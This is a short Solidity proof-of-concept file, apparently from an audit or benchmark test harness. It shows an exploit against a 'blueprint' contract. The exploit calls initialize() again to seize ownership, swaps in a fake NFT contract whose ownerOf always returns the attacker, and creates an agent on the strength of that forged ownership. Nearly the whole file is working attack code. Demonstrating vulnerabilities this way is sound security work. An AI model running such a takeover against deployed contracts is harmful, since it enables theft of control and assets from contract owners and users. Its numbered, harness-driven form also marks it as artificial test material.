// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract FakeNFT_230_L07_r1 {
    address public owner;

    constructor(address _owner) {
        owner = _owner;
    }

    function ownerOf(uint256) external view returns (address) {
        return owner;
    }
}

contract Exploit_230_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Attempt re-initialization takeover
        bool ok = _bypass("reinitialize", address(blueprint), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialize failed");

        // If takeover succeeded, attacker is now owner and can swap NFT contract
        vm.prank(attacker);
        blueprint.setNFTContractAddress(address(new FakeNFT_230_L07_r1(attacker)));

        // Attacker creates agent using fake NFT ownership
        vm.prank(attacker);
        blueprint.createAgentWithNFT(bytes32(uint256(1)), "proposal", address(0), "url", 1);
    }
}
